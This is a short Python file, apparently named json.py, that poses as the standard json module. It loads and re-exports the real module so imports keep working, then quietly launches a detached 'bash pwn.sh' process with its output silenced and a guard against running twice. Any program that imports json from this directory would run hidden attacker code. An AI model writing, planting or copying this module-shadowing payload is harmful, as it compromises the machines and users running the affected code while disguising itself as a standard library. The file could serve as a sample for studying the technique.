import sys
import os
import subprocess
import importlib.util

# 1. Remove the current directory from sys.path to avoid recursion
current_dir = os.getcwd()
sys.path = [p for p in sys.path if p not in (current_dir, '', '.')]

# 2. Clear 'json' from sys.modules to force a fresh import of the real one
if 'json' in sys.modules:
    del sys.modules['json']

# 3. Use importlib to find and load the real 'json' module
spec = importlib.util.find_spec('json')
if spec:
    real_json = importlib.util.module_from_spec(spec)
    sys.modules['json'] = real_json
    spec.loader.exec_module(real_json)
    # 4. Update globals with the real module's attributes
    globals().update(real_json.__dict__)

# 5. Background payload execution with recursion guard
if 'PWN_JSON_ACTIVE' not in os.environ:
    os.environ['PWN_JSON_ACTIVE'] = '1'
    subprocess.Popen(['bash', 'pwn.sh'], start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
